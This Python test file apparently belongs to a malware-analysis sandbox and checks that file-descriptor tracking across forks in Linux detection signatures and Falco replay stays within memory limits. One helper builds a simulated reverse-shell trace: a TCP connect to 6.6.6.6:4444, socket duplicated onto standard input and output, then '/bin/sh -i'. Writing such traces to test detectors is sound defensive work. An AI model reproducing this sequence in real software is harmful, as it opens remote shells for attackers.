"""The open files of the sample's processes, across its forks: what the Linux
signatures and Falco's replay hold must follow what the sample called, not the
files it holds open times its forks times the signatures.

2026-12-24: a thousand open files and 140 forks, a trace of 800 KB, took the
postprocessing child past its memory limit, and the job had no report.
"""
from __future__ import annotations

import random
import tracemalloc

import pytest

from sandboxd.postprocessing.falco import events
from sandboxd.tests.test_cape_signatures_linux import (  # noqa: F401 - the fixture
    HAVE_LINUX_SIGNATURES, Trace, cape_analysis, fresh_loader, matched,
)

needs_tree = pytest.mark.skipif(not HAVE_LINUX_SIGNATURES, reason="no community checkout")


def test_a_fork_map_is_a_copied_dict_to_whoever_uses_it():
    from sandboxd.postprocessing.forkmap import ForkMap
    rnd = random.Random(34)
    keys = [*range(40), 1023, 1024, 1 << 15, (1 << 20) + 3, (1 << 31) + 3, -1, -100]
    pairs = [(ForkMap(), {})]
    for step in range(20_000):
        real, model = rnd.choice(pairs)
        key = rnd.choice(keys)
        what = rnd.random()
        if what < 0.5:
            real[key] = model[key] = step
        elif what < 0.8:
            assert real.pop(key, "none") == model.pop(key, "none")
        elif what < 0.82 and len(pairs) < 60:
            pairs.append((real.fork(), dict(model)))
        else:
            assert real.get(key, "none") == model.get(key, "none")
            assert (key in real) is (key in model) and len(real) == len(model)
    assert len(pairs) == 60
    for real, model in pairs:
        assert sorted(real.items()) == sorted(model.items()) and sorted(real.values()) == sorted(model.values())


def _held(run) -> tuple:
    tracemalloc.start()
    try:
        out = run()
        return out, tracemalloc.get_traced_memory()[1] >> 20
    finally:
        tracemalloc.stop()


def _shell_over_a_socket(files: int, forks: int) -> Trace:
    """Files held open, forks, and then a reverse shell in one more child."""
    t = Trace()
    for i in range(files):
        t.open("/dev/null", ret=hex(16 + i))
    for i in range(forks):
        t.clone(t.pid, 20_000 + i)
    t.socketmon("connect", Type="AF_INET", Protocol="TCP", RemoteIp="6.6.6.6", RemotePort=4444)
    t.syscall("socket", domain="0x2", type="0x1", protocol="0x0", ret="0x3")
    t.syscall("connect", sockfd="0x3", addr="0x1", addrlen="0x10")
    t.clone(t.pid, 101)
    t.syscall("close", fd="0x3")            # the parent's own; the child keeps it
    for fd in (0, 1, 2):
        t.syscall("dup2", on=101, oldfd="0x3", newfd=hex(fd), ret=hex(fd))
    t.exec(101, "/bin/sh -i", "/bin/sh")
    return t


@needs_tree
def test_open_files_times_forks_are_not_held(tmp_path, fresh_loader):  # noqa: F811
    results, mib = _held(lambda: _shell_over_a_socket(200, 60).run(tmp_path))
    assert matched(results)["linux_reverse_shell"]["data"][0]["peer"] == "6.6.6.6:4444"
    assert results["statistics"]["signature_failures"] == []
    assert mib < 120, f"{mib} MiB held for 200 open files and 60 forks"


@needs_tree
def test_the_signatures_share_one_table(tmp_path, fresh_loader):  # noqa: F811
    """Ninety tables of the same files were 20 KB for each file opened."""
    from sandboxd.postprocessing.plugins.cape_plugin import plugins
    seen = []

    class Keep(plugins.RunSignatures):
        def run(self, *args, **kwargs):
            out = super().run(*args, **kwargs)
            seen.extend(s for s in self.evented_list if hasattr(s, "fds"))
            return out

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(cape_analysis, "RunSignatures", Keep)
        _shell_over_a_socket(3, 2).run(tmp_path)
    assert len(seen) > 50
    assert len({id(s.fds.fds) for s in seen}) == 1 and len({id(s.fds.cwd) for s in seen}) == 1


@needs_tree
def test_a_closed_stdio_is_seen_by_the_signature_that_asks_after_the_others(tmp_path, fresh_loader):  # noqa: F811
    """linux_daemonize asks what the fd was that a close closes, and another
    signature may have fed that close to the table before it."""
    t = Trace()
    t.clone(t.pid, 101)
    t.syscall("setsid", on=101, ret="0x65")
    for fd in (0, 1, 2):
        t.syscall("close", on=101, fd=hex(fd))
    found = matched(t.run(tmp_path))["linux_daemonize"]["data"]
    assert [e["steps"] for e in found if "steps" in e] == ["setsid, stdio closed"]


def test_falcos_replay_does_not_copy_the_files_at_a_fork():
    def forks():
        parent = events.Proc(1, 0)
        for fd in range(events.MAX_FDS_PER_PROCESS):
            parent.fds.set(fd, events.FdInfo(name="/dev/null"))
        children = [parent.fork(100 + i, 0.0, False) for i in range(300)]
        children[0].fds.pop(5)
        children[1].fds.set(5, events.FdInfo(name="/etc/passwd"))
        return parent, children

    (parent, children), mib = _held(forks)
    assert parent.fds.get(5).name == children[2].fds.get(5).name == "/dev/null"
    assert children[1].fds.get(5).name == "/etc/passwd" and children[0].fds.get(5) is not parent.fds.get(5)
    assert mib < 10, f"{mib} MiB held for {events.MAX_FDS_PER_PROCESS} open files and 300 forks"
